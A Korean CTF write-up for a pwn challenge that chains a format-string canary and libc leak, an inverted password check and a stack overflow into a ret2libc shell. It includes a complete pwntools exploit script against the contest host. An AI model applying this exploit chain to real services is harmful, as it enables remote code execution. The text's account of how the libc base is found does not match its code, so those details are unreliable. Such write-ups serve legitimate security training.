---
{"title":"Gate gate gate","date":"2026-11-28","category":"ctf","section":["나이츠 프론티어에서 팀을 모아 온라인 CTF 참여하기"],"tags":["N0v4CTF 2026","나이츠 프론티어","pwn"],"summary":"N0v4 CTF 2026 pwn 문제 풀이."}
---

# Gate gate gate

[대회 후기](/posts/2026-11-29-knights-frontier-online-ctf.html)

## 취약점

마지막 입력은 64바이트 버퍼에 `read(0, buffer, 0x100)`으로 최대 256바이트를 읽어 스택을 덮을 수 있다.

스택 카나리는 첫 단계의 출력 기능으로 유출할 수 있다.

## 첫째 문: 숨겨진 숫자 읽기

첫 입력을 출력하는 코드가 사용자의 글을 서식 문자열로 취급한다. `%15$p|%21$p`를 보내면 내부의 15번째와 21번째 값이 주소처럼 출력된다.

15번째 값은 카나리이고, 21번째 값은 시스템 라이브러리 안의 주소다. 프로그램은 `Debug leak: 0x...` 형태로 `puts` 함수의 주소도 알려준다. 유출한 `puts` 주소와 알려진 오프셋으로 libc 기준 주소를 계산한다.

## 둘째 문: 비밀번호 되돌리기

프로그램에는 7바이트짜리 목표값 `31 a0 15 9d ae 32 2d`가 들어 있다. 비밀번호의 각 바이트에 XOR, 덧셈, 비트 회전 같은 변환을 차례로 하고, 앞에서 읽은 카나리와 `puts` 주소에서 만든 키를 섞어 비교한다.

비트 회전과 덧셈을 포함한 변환을 역순으로 적용해 해당 연결의 비밀번호를 계산했다. 첫 문에서 얻은 두 값이 매번 달라지므로 비밀번호도 연결할 때마다 새로 만든다.

## 셋째 문: 긴 입력으로 실행 흐름 바꾸기

비밀번호를 통과하면 `Ohhh! Say something:`이 나타난다. 여기서 긴 입력을 보내면 다음 순서로 메모리에 들어간다.

```text
64바이트 입력 공간 | 8바이트 여유 | 8바이트 카나리 | 8바이트 저장된 프레임 주소 | 돌아갈 주소
```

앞의 72바이트를 채우고, 유출한 카나리를 정확히 써서 검사를 통과했다. 그 뒤 돌아갈 주소를 시스템 라이브러리의 짧은 코드 조각들로 바꿨다. `pop rdi; ret` 조각은 `/bin/sh` 문자열의 주소를 첫 번째 인자로 놓는다. 이어 `system` 함수를 호출하도록 연결했다.

원격 셸에서 `/home/ctfuser/flag.txt`를 읽었다.

## 풀이 코드

`pwntools`가 필요하다. 아래 코드를 `solve.py`로 저장하고 `python3 solve.py`로 실행한다. libc 오프셋은 문제의 제공 파일에서 추출한 값이다.

```python
#!/usr/bin/env python3
"""Gate gate gate: leak canary/libc, invert the password hash, then ret2libc."""

import re

from pwn import context, flat, remote


HOST, PORT = "103.153.74.191", 9004
context.arch = "amd64"
LIBC_RET_OFFSET = 0x29659
POP_RDI_OFFSET = 0x2A3E5
BIN_SH_OFFSET = 0x1D8678
SYSTEM_OFFSET = 0x50D00
PURE_HASH = bytes.fromhex("31a0159dae322d")
RECIPE = [(0, 0x5A), (2, 3), (1, 0x11), (0, 0x7F),
          (3, 5), (1, 0x22), (2, 1), (4, 0xFB)]


def rol8(x, n):
    return ((x << n) | (x >> (8 - n))) & 255


def ror8(x, n):
    return ((x >> n) | (x << (8 - n))) & 255


def unhash(value):
    for op, arg in reversed(RECIPE):
        if op == 0:
            value ^= arg
        elif op == 1:
            value = (value - arg) & 255
        elif op == 2:
            value = ror8(value, arg)
        elif op == 3:
            value = rol8(value, arg)
        elif op == 4:
            if value >= arg:
                raise ValueError("No modulo preimage for this session")
    return value


for attempt in range(12):
    conn = remote(HOST, PORT, timeout=5)
    try:
        conn.recvuntil(b"> ")
        conn.send(b"%15$p|%21$p\n")
        output = conn.recvuntil(b"Password:\n> ", timeout=5)
        first_line = output.split(b"\n", 1)[0]
        canary, start_main_return = (int(value, 16) for value in first_line.split(b"|"))
        puts = int(re.search(rb"Debug leak: (0x[0-9a-f]+)", output).group(1), 16)
        key = (canary ^ (canary >> 8) ^ puts ^ (puts >> 8)) & 255
        password = bytes(unhash(x ^ key) for x in PURE_HASH)
        if b"\x00" in password or b"\n" in password:
            conn.close()
            continue

        conn.send(password + b"\n")
        result = conn.recvuntil(b"Ohhh! Say something:\n> ", timeout=5)
        if b"Success!" not in result:
            conn.close()
            continue

        # The handout libc is Ubuntu 2.35-0ubuntu3.13; the service uses
        # 2.35-0ubuntu3.18. Slot 21 leaks __libc_start_main_ret at 0x29d90.
        libc_base = start_main_return - 0x29D90
        if libc_base & 0xFFF:
            raise RuntimeError("libc base was not page aligned")
        ret = libc_base + LIBC_RET_OFFSET
        pop_rdi = libc_base + POP_RDI_OFFSET
        bin_sh = libc_base + BIN_SH_OFFSET
        payload = flat(b"A" * 72, canary, b"B" * 8, ret,
                       pop_rdi, bin_sh, libc_base + SYSTEM_OFFSET)
        conn.send(payload)
        conn.recvuntil(b"Success\n", timeout=5)
        conn.sendline(b"cat /home/ctfuser/flag.txt")
        reply = conn.recvrepeat(2)
        match = re.search(rb"NVR\{[^}]+\}", reply)
        if not match:
            raise RuntimeError(repr(reply[:400]))
        print(match.group().decode())
        conn.close()
        break
    except (ValueError, EOFError):
        conn.close()
else:
    raise RuntimeError("No usable session or flag")
```

원격 응답:

```text
NVR{p4ssed_4ll_g4t3s_succ3ss}
```
